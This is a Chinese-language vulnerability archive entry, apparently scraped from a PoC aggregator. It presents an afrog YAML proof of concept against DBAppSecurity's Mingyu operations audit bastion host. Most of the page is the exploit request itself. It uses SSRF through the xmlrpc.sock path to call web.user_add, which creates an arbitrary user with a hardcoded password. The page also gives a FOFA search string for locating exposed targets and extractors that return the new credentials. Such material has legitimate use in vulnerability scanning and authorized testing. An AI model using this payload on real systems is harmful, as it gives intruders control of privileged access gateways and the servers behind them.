---
title: 'dbappsecurity-mingyu-xmlrpc-sock-adduser: 安恒 明御运维审计与风险控制系统 xmlrpc.sock 任意用户添加漏洞'
cve: ''
severity: 高危
type: ''
vendor: 安恒
product: 安恒 明御运维审计与风险控制系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-xmlrpc-sock-adduser.yaml
biupoc_url: https://poc.biu.life/ti/qAwio8KJ9GyY4wxGkEWd1A-JGhnqyBRkMFYsLaPIjclakXeiBm1xhqbnBfPXLyysGMp1MNFwTZV_mIaPpagy7d3ZC6E-E4GxIoe5bf1e0e2lnvV6NABYlLDstWzdIdUZwYNfdaJuzbfMhPl3MLSplf5nqQTQzn6Ug7CYqLMMwqUD69jSXEGwL9PQknO0v-pDLXIo5XjQ
references:
- https://github.com/Ershu1/2023_Hvv/blob/main/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-594-1-1.html
- https://github.com/yujiangxian/pocwiki/blob/main/%E5%AE%89%E6%81%92/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%A0%A1%E5%9E%92%E6%9C%BA/%E5%AE%89%E6%81%92%E5%A0%A1%E5%9E%92%E6%9C%BA%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1961502.html
- https://nvd.nist.gov/vuln/detail/CVE-2023-7325
- https://www.vulncheck.com/advisories/mingyu-operations-and-maintenance-audit-and-risk-control-system-xmirpc-sock-ssrf
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20xmlrpc.sock%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/comprehensive/docs/networkdevice-poc
- https://vuldb.com/?id.330740
- https://peiqi.wgpsec.org/wiki/iot/%E5%AE%89%E6%81%92/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20xmlrpc.sock%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
---

# dbappsecurity-mingyu-xmlrpc-sock-adduser: 安恒 明御运维审计与风险控制系统 xmlrpc.sock 任意用户添加漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qAwio8KJ9GyY4wxGkEWd1A-JGhnqyBRkMFYsLaPIjclakXeiBm1xhqbnBfPXLyysGMp1MNFwTZV_mIaPpagy7d3ZC6E-E4GxIoe5bf1e0e2lnvV6NABYlLDstWzdIdUZwYNfdaJuzbfMhPl3MLSplf5nqQTQzn6Ug7CYqLMMwqUD69jSXEGwL9PQknO0v-pDLXIo5XjQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：安恒 明御运维审计与风险控制系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

安恒 明御运维审计与风险控制系统 xmlrpc.sock 接口存在SSRF漏洞，通过漏洞可以添加任意用户控制堡垒机fofa: "明御运维审计与风险控制系统"

## PoC

```yaml
id: dbappsecurity-mingyu-xmlrpc-sock-adduser

info:
  name: 安恒 明御运维审计与风险控制系统 xmlrpc.sock 任意用户添加漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    安恒 明御运维审计与风险控制系统 xmlrpc.sock 接口存在SSRF漏洞，通过漏洞可以添加任意用户控制堡垒机
    fofa: "明御运维审计与风险控制系统"
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HiKVISION%20综合安防管理平台%20env%20信息泄漏漏洞.html
  tags: dbappsecurity,adduser
  created: 2023/08/10

set:
  uname: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /service/?unix:/../../../../var/run/rpc/xmlrpc.sock|http://{{uname}}/wsrpc
      body: |
        <?xml version="1.0"?>  
        <methodCall>
        <methodName>web.user_add</methodName>
        <params>
        <param>
        <value>
        <array>
        <data>
        <value>
        <string>admin</string>
        </value>
        <value>
        <string>5</string>
        </value>
        <value>
        <string>10.0.0.1</string>
        </value>
        </data>
        </array>
        </value>
        </param>
        <param>
        <value>
        <struct>
        <member>
        <name>uname</name>
        <value>
        <string>{{uname}}</string>
        </value>
        </member>
        <member>
        <name>name</name>
        <value>
        <string>{{uname}}</string>
        </value>
        </member>
        <member>
        <name>pwd</name>
        <value>
        <string>1qaz@3edC12345</string>
        </value>
        </member>
        <member>
        <name>authmode</name>
        <value>
        <string>1</string>
        </value>
        </member>
        <member>
        <name>deptid</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>email</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>mobile</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>comment</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>roleid</name>
        <value>
        <string>102</string>
        </value>
        </member>
        </struct></value>
        </param>
        </params>
        </methodCall>
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'<methodResponse>') && 
      response.body.bcontains(b'<params>') && 
      response.body.bcontains(b'"uname":') &&
      response.body.bcontains(b'"mtime":') &&
      response.body.bcontains(b'"rolename":') &&
      response.body.bcontains(bytes(uname))
    extractors:
      - type: regex
        extractor:
          ext1: '"\"uname\": \"(?P<user>.*?)\"".bsubmatch(response.body)'
          user: ext1["user"]
      - type: word
        extractor:
          pass: "1qaz@3edC12345"
expression: r0()
```

独立文件：[`pocs/2025/2025_dbappsecurity-mingyu-xmlrpc-sock-adduser-安恒-明御运维审计与风险控制系统-xmlrpc-sock-任意用户添加漏洞.yaml`](../../pocs/2025/2025_dbappsecurity-mingyu-xmlrpc-sock-adduser-安恒-明御运维审计与风险控制系统-xmlrpc-sock-任意用户添加漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-xmlrpc-sock-adduser.yaml
- https://github.com/Ershu1/2023_Hvv/blob/main/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-594-1-1.html
- https://github.com/yujiangxian/pocwiki/blob/main/%E5%AE%89%E6%81%92/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%A0%A1%E5%9E%92%E6%9C%BA/%E5%AE%89%E6%81%92%E5%A0%A1%E5%9E%92%E6%9C%BA%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1961502.html
- https://nvd.nist.gov/vuln/detail/CVE-2023-7325
- https://www.vulncheck.com/advisories/mingyu-operations-and-maintenance-audit-and-risk-control-system-xmirpc-sock-ssrf
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20xmlrpc.sock%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/comprehensive/docs/networkdevice-poc
- https://vuldb.com/?id.330740
- https://peiqi.wgpsec.org/wiki/iot/%E5%AE%89%E6%81%92/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20xmlrpc.sock%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
